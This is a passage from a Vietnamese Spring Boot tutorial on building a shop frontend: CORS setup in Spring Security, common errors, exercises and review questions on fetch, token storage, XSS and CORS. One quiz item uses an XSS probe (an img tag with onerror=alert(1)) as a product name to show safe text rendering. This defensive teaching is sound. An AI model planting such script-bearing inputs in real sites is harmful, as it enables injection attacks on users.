Câu hỏi trước không mang token, nên bị chính lớp bảo mật của ta từ chối.

### 7.2. Cho phép

Trong `SecurityConfig.java`, thay:

```java
        return http
                .csrf(csrf -> csrf.disable())                                               // (1)
```

thành:

```java
        return http
                .cors(Customizer.withDefaults())                    // trả lời OPTIONS trước khi kiểm tra đăng nhập
                .csrf(csrf -> csrf.disable())                                               // (1)
```

Cần import thêm: `org.springframework.security.config.Customizer`, `org.springframework.web.cors.CorsConfiguration`, `org.springframework.web.cors.CorsConfigurationSource`, `org.springframework.web.cors.UrlBasedCorsConfigurationSource`.

Thêm vào cuối class `SecurityConfig`, trước dấu `}` cuối cùng:

```java
    @Bean
    CorsConfigurationSource corsConfigurationSource() {
        CorsConfiguration config = new CorsConfiguration();
        config.setAllowedOrigins(List.of("http://localhost:5173"));             // đúng nguồn được phép, đừng ghi "*"
        config.setAllowedMethods(List.of("GET", "POST", "PUT", "PATCH", "DELETE"));
        config.setAllowedHeaders(List.of("Authorization", "Content-Type"));
        UrlBasedCorsConfigurationSource source = new UrlBasedCorsConfigurationSource();
        source.registerCorsConfiguration("/api/**", config);
        return source;
    }
```

**Trả về `200 OK`:**

```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: http://localhost:5173
Access-Control-Allow-Methods: GET,POST,PUT,PATCH,DELETE
Access-Control-Allow-Headers: authorization

```

Project của ta phục vụ giao diện **cùng nguồn** với API nên không cần đoạn này. Biết để dùng khi tách riêng.

> **Postman gọi được mà trình duyệt không gọi được** là dấu hiệu chắc chắn của CORS. Luật này do **trình duyệt** áp dụng để bảo vệ người dùng, Postman không phải trình duyệt. Nó cũng không bảo vệ máy chủ của bạn khỏi ai cả.

---

## 8. Nhìn lại và lưu

```text
src/main/resources/static/
├── admin.html  # mới, khung trang quản lý
├── admin.js    # mới
├── api.js      # mới, nơi duy nhất gọi API
├── index.html  # mới, khung trang mua hàng
├── shop.js     # mới, sản phẩm, giỏ, đơn, tài khoản
└── style.css   # mới
```

Nhìn lại những quyết định ở phía máy chủ đã làm giao diện nhẹ đi thế nào:

| Quyết định | Bài | Giao diện được lợi |
| :--- | :---: | :--- |
| Response kèm sẵn tên danh mục | 11 | Không phải gọi thêm API để tra tên |
| Mọi lỗi một khuôn | 12 | Xử lý lỗi viết một lần |
| Bộ lọc là tham số có tên | 14 | Form gửi thẳng |
| Máy chủ tính tiền | 8 | Không bao giờ hiện sai tổng |
| Trả `available` | 8 | Khỏi tự suy ra từ số tồn |

```bash
git add .
git commit -m "Bài 18: trang bán hàng và trang quản lý"
```

---

## 9. Đoán kết quả

### 9.1. Tên sản phẩm chứa thẻ HTML

An thêm sản phẩm tên `<b>Loa</b> <img src=x onerror=alert(1)>`. Trang chủ hiện gì?

<details>
<summary><b>Xem đáp án</b></summary>

Hiện **nguyên văn** từng chữ, kể cả dấu ngoặc nhọn, và không có hộp thoại nào bật lên:

![Ô sản phẩm hiện nguyên văn tên có thẻ HTML, không chạy mã](https://raw.githubusercontent.com/Winhmm/internship-interview-prep/assets/spring-boot/shop-18-xss.png)

Hàm `el` đưa chuỗi vào bằng `append`, trình duyệt coi đó là chữ. Máy chủ cũng không cần "lọc" dấu ngoặc: dữ liệu cứ lưu đúng như người ta gõ, và nơi **hiện ra** chịu trách nhiệm hiện cho đúng.

</details>

### 9.2. Sửa giá trong trình duyệt

Khách rành kỹ thuật mở F12, sửa chữ "920.000 đ" thành "1.000 đ" rồi bấm đặt hàng. Đơn ghi giá bao nhiêu?

<details>
<summary><b>Xem đáp án</b></summary>

**920.000.** Trang không hề gửi giá lên. `PlaceOrderRequest` không có trường giá, máy chủ tự lấy từ database. Khách chỉ vừa sửa chữ trên màn hình của chính mình.

</details>

### 9.3. Mở hai tab

Bình mở hai tab, cả hai đều có giỏ hàng gồm một cái chuột. Đặt hàng ở tab 1. Sang tab 2, bấm đặt hàng luôn không tải lại. Chuyện gì xảy ra?

<details>
<summary><b>Xem đáp án</b></summary>

Tab 2 gọi `cart.items()`, hàm này đọc `localStorage` **ngay lúc bấm**. Tab 1 đã xóa giỏ, nên tab 2 gửi danh sách rỗng, và nhận về "Giỏ hàng đang trống" từ `@NotEmpty`. May mắn nhờ hai điều: giỏ dùng chung giữa các tab, và máy chủ luôn kiểm tra.

</details>

---

## 10. Lỗi thường gặp

| Hiện tượng | Nguyên nhân | Cách sửa |
| :--- | :--- | :--- |
| Trang trắng, console báo `Failed to load module script` | Sai đường dẫn file `.js`, hoặc mở file trực tiếp bằng `file://` | Luôn mở qua `http://localhost:8080` |
| Sửa file mà trang không đổi | Trình duyệt giữ bản cũ, hoặc IntelliJ chưa chép sang `target` | `Ctrl+F5`, bấm **Build Project** |
| `blocked by CORS policy` | Giao diện khác nguồn với API | Mục 7 |
| 401 ở mọi API | Token hết hạn, hoặc thiếu chữ `Bearer ` | Đăng nhập lại |
| 415 | Quên `Content-Type: application/json` | Mục 4 |
| `Unexpected end of JSON input` | Đọc JSON từ response 204 | Mục 4, số 3 |
| Tải ảnh lên báo 400 `Required part 'file' is not present` | Tên trường không phải `file`, hoặc tự ghi `Content-Type` cho `FormData` | Để trình duyệt tự ghi |
| `/admin.html` trống trơn | Chưa đăng nhập, hoặc không phải `ADMIN` | Đúng ý đồ |

---

## 11. Tóm tắt nhanh

> [!NOTE]
> - File trong `resources/static` được gửi thẳng cho trình duyệt.
> - Giao diện chạy **trên máy khách**: không giữ được bí mật, không được tin.
> - Gom mọi lời gọi vào **một** hàm: gắn token, đổi JSON, đọc lỗi, xử lý 401.
> - `fetch` không coi 404, 500 là lỗi, phải xem `response.ok`.
> - Giỏ hàng chỉ có mã và số lượng, giá luôn hỏi máy chủ.
> - Chống **XSS**: đưa dữ liệu vào bằng `textContent`, không dùng `innerHTML`.
> - **Giấu nút không phải là bảo mật.** Khóa ở API.
> - **CORS** do trình duyệt áp dụng khi khác nguồn. Máy chủ phải nói rõ cho phép ai.

**Trả lời phỏng vấn trong 30 giây:** *"Frontend gọi REST API bằng fetch, gửi JWT trong header Authorization. Em gom vào một API client để xử lý chung token, lỗi theo Problem Details và 401. Token để ở localStorage thì đơn giản nhưng phải chống XSS thật kỹ, còn cookie HttpOnly thì phải chống CSRF. CORS là cơ chế của trình duyệt: khi khác origin, trình duyệt gửi preflight OPTIONS và chỉ cho JavaScript đọc response nếu server trả Access-Control-Allow-Origin phù hợp. Trong Spring Security phải bật cors() để preflight được trả lời trước bước xác thực. Mọi kiểm tra ở frontend chỉ để tiện cho người dùng, server luôn kiểm tra lại."*

---

## 12. Bài tập thực hành

> [!TIP]
> **Cách luyện:** tự làm trước rồi mới mở gợi ý. Cách của bạn khác lời giải mà chạy đúng thì vẫn đúng.

### 12.1. Dễ: Lọc theo giá thấp nhất

API đã có `minPrice` từ bài 14, nhưng trang chưa có ô nhập. Thêm vào.

<details>
<summary><b>Gợi ý</b></summary>

Chỉ cần một thẻ `input` đúng tên. Vì sao không phải sửa `shop.js`?

</details>

<details>
<summary><b>Lời giải</b></summary>

Thêm vào `index.html`, ngay trước `<input name="maxPrice"`:

```html
            <input name="minPrice" type="number" min="0" step="1000" placeholder="Giá từ">
```

`loadProducts` duyệt mọi ô trong form và gửi đi với đúng `name` của nó. `ProductFilter` nhận theo tên. Hai đầu thống nhất tên thì ở giữa không phải làm gì.

</details>

### 12.2. Vừa: Xem chi tiết đơn

Trong "Đơn của tôi", bấm vào mã đơn thì hiện các món trong đơn đó ngay bên dưới bảng.

<details>
<summary><b>Gợi ý</b></summary>

`GET /api/orders/{id}` đã trả đủ `items`. Thêm một `div` rỗng dưới bảng, bấm thì gọi API rồi dùng lại hàm `table`.

</details>

<details>
<summary><b>Lời giải</b></summary>

Trong `index.html`, thay:

```html
        <div id="order-list"></div>
```

thành:

```html
        <div id="order-list"></div>
        <div id="order-detail" style="margin-top: 20px"></div>
```

Trong `shop.js`, thay:

```javascript
            '#' + o.id, new Date(o.createdAt).toLocaleString('vi-VN'), money(o.total), STATUS[o.status],
```

thành:

```javascript
            el('button', { className: 'plain', onclick: () => showOrder(o.id) }, '#' + o.id),
            new Date(o.createdAt).toLocaleString('vi-VN'), money(o.total), STATUS[o.status],
```

Thêm vào `shop.js`, ngay trước `async function cancelOrder(id)`:

```javascript
async function showOrder(id) {
    try {
        const order = await api(`/api/orders/${id}`);
        $('#order-detail').replaceChildren(
            el('h1', {}, `Đơn #${order.id}, giao tới ${order.address}`),
            table(['Sản phẩm', 'Đơn giá', 'Số lượng', 'Thành tiền'],
                order.items.map(i => [i.name, money(i.unitPrice), i.quantity, money(i.amount)])));
    } catch (error) {
        showError(error);
    }
}
```

Tên và giá hiện ra là của **lúc mua**, đúng như bài 13 đã chụp lại.

</details>

### 12.3. Khó: Tự đăng xuất đúng lúc

Token hết hạn sau 2 giờ, nhưng trang chỉ biết khi gọi API và nhận 401. Hãy làm cho trang **tự** đăng xuất và báo cho khách đúng lúc hết hạn.

<details>
<summary><b>Gợi ý</b></summary>

Thời điểm hết hạn nằm ngay trong token, ở claim `exp` (tính bằng giây). Phần thân là Base64 kiểu URL. Dùng `setTimeout`. Đừng quên trường hợp khách mở lại trang khi token đã hết hạn từ lâu.

</details>

<details>
<summary><b>Lời giải</b></summary>

Thêm vào `api.js`:

```javascript
export function millisLeft() {
    if (!session.get()) return 0;
    const body = session.get().token.split('.')[1].replaceAll('-', '+').replaceAll('_', '/');
    return JSON.parse(atob(body)).exp * 1000 - Date.now();      // chỉ ĐỌC, việc kiểm tra chữ ký là của máy chủ
}
```

Trong `shop.js`, gọi ở cuối hàm `showAccount`:

```javascript
clearTimeout(showAccount.timer);
if (user) {
    showAccount.timer = setTimeout(() => {
        logout();
        say('Phiên đăng nhập đã hết hạn, mời bạn đăng nhập lại', true);
    }, Math.max(millisLeft(), 0));
}
```

Token đã hết hạn từ trước thì thời gian chờ là 0, khách được đăng xuất ngay khi mở trang. Đây là cho khách tiện. Người quyết định token còn hạn hay không **vẫn là máy chủ**, vì đồng hồ trên máy khách có thể sai, hoặc bị chỉnh.

</details>

---

## 13. Câu hỏi ôn tập

### File tĩnh và fetch

<details>
<summary><b>Câu 1:</b> Đặt file ở đâu để Spring Boot gửi thẳng cho trình duyệt?</summary>

Trong `src/main/resources/static`.

</details>

<details>
<summary><b>Câu 2:</b> Mở <code>http://localhost:8080/</code> thì nhận file nào?</summary>

File `static/index.html`.

</details>

<details>
<summary><b>Câu 3:</b> JavaScript của trang chạy ở đâu?</summary>

Trong trình duyệt, trên máy của khách.

</details>

<details>
<summary><b>Câu 4:</b> Client-side rendering là gì?</summary>

Trình duyệt nhận khung trang trống, rồi JavaScript gọi API lấy dữ liệu và tự dựng nội dung.

</details>

<details>
<summary><b>Câu 5:</b> <code>fetch</code> nhận mã 404 thì có ném exception không?</summary>

Không, chỉ ném khi không gửi được request. Phải tự kiểm tra `response.ok`.

</details>

<details>
<summary><b>Câu 6:</b> Vì sao không đọc JSON từ response 204?</summary>

Vì thân của nó rỗng, đọc sẽ lỗi.

</details>

<details>
<summary><b>Câu 7:</b> Gửi JSON lên thì phải ghi header nào?</summary>

`Content-Type: application/json`.

</details>

<details>
<summary><b>Câu 8:</b> Khi gửi <code>FormData</code> có file, vì sao không tự ghi <code>Content-Type</code>?</summary>

Trình duyệt phải tự ghi kèm ranh giới phân cách các phần, tự ghi tay sẽ thiếu.

</details>

<details>
<summary><b>Câu 9:</b> Vì sao nên gom mọi lời gọi API vào một hàm?</summary>

Để gắn token, đọc lỗi và xử lý 401 chỉ viết một lần.

</details>

<details>
<summary><b>Câu 10:</b> Vì sao đợi 300 mili giây sau khi khách gõ mới tìm?</summary>

Để không gửi một request cho mỗi phím gõ.

</details>

### Lưu ở trình duyệt

<details>
<summary><b>Câu 11:</b> Giỏ hàng trong <code>localStorage</code> chứa gì?</summary>

Chỉ mã sản phẩm và số lượng.

</details>

<details>
<summary><b>Câu 12:</b> Vì sao không lưu giá trong giỏ hàng?</summary>

Giá có thể đã thay đổi, và khách tự sửa được dữ liệu trong trình duyệt của họ.

</details>

<details>
<summary><b>Câu 13:</b> Cất token ở <code>localStorage</code> có rủi ro gì?</summary>

Bất kỳ JavaScript nào chạy trên trang cũng đọc được, nên lỗ hổng XSS sẽ làm lộ token.

</details>

<details>
<summary><b>Câu 14:</b> Cookie <code>HttpOnly</code> khác <code>localStorage</code> thế nào?</summary>

JavaScript không đọc được nó, nhưng trình duyệt tự gửi kèm nên phải chống CSRF.

</details>

<details>
<summary><b>Câu 15:</b> Nhận 401 khi đang có token thì trang nên làm gì?</summary>

Xóa token cũ và đưa khách về trang đăng nhập.

</details>

### An toàn

<details>
<summary><b>Câu 16:</b> XSS là gì?</summary>

Là lỗ hổng cho phép mã của kẻ xấu chạy trong trang của mình, trên trình duyệt của người khác.

</details>

<details>
<summary><b>Câu 17:</b> Vì sao <code>innerHTML</code> nguy hiểm?</summary>

Nó biến chuỗi thành thẻ HTML thật, kể cả thẻ có mã chạy kèm.

</details>

<details>
<summary><b>Câu 18:</b> Đưa dữ liệu vào trang thế nào cho an toàn?</summary>

Dùng `textContent` hoặc `append` với chuỗi, trình duyệt sẽ coi là chữ.

</details>

<details>
<summary><b>Câu 19:</b> Giấu nút "Quản lý" với khách thường có phải là bảo mật không?</summary>

Không, chỉ là cho gọn. Bảo mật nằm ở việc API kiểm tra quyền.

</details>

<details>
<summary><b>Câu 20:</b> Khách không phải quản lý mở <code>/admin.html</code> thì thấy gì?</summary>

Thấy khung trang, nhưng không có dữ liệu vì API trả 403.

</details>

<details>
<summary><b>Câu 21:</b> Khách sửa giá trên màn hình bằng F12 thì đơn hàng có bị ảnh hưởng không?</summary>

Không, trang không gửi giá, máy chủ tự lấy giá từ database.

</details>

<details>
<summary><b>Câu 22:</b> Khóa nút khi đang gửi đơn để làm gì?</summary>

Để bấm hai lần liên tiếp không tạo hai đơn.

</details>

### CORS

<details>
<summary><b>Câu 23:</b> Origin gồm những phần nào?</summary>

Giao thức, tên miền và cổng.

</details>

<details>
<summary><b>Câu 24:</b> CORS do ai áp dụng?</summary>

Do trình duyệt.

</details>

<details>
<summary><b>Câu 25:</b> Vì sao Postman gọi được mà trình duyệt bị chặn?</summary>

Postman không phải trình duyệt nên không áp dụng luật CORS.

</details>

<details>
<summary><b>Câu 26:</b> Máy chủ cho phép một nguồn khác bằng cách nào?</summary>

Trả về header `Access-Control-Allow-Origin` có tên nguồn đó.

</details>

<details>
<summary><b>Câu 27:</b> Preflight là gì?</summary>

Là request `OPTIONS` trình duyệt gửi trước để hỏi xem request thật có được phép không.

</details>

<details>
<summary><b>Câu 28:</b> Vì sao phải bật <code>cors()</code> trong Spring Security?</summary>

Để preflight được trả lời trước khi bị kiểm tra đăng nhập, vì nó không mang token.

</details>

<details>
<summary><b>Câu 29:</b> Vì sao không nên cho phép mọi nguồn bằng dấu <code>*</code>?</summary>

Vì khi đó trang lạ nào cũng gọi được API của mình từ trình duyệt của khách.

</details>

<details>
<summary><b>Câu 30:</b> Project này có cần cấu hình CORS không?</summary>

Không, vì giao diện và API cùng một nguồn.

</details>

---

| [« Bài 17: Việc chạy nền](./17-background-work.md) | [Về đầu trang](#bài-18-trang-bán-hàng-storefront) | [Bài 19: Kiểm thử »](./19-testing.md) |
| :--- | :---: | ---: |
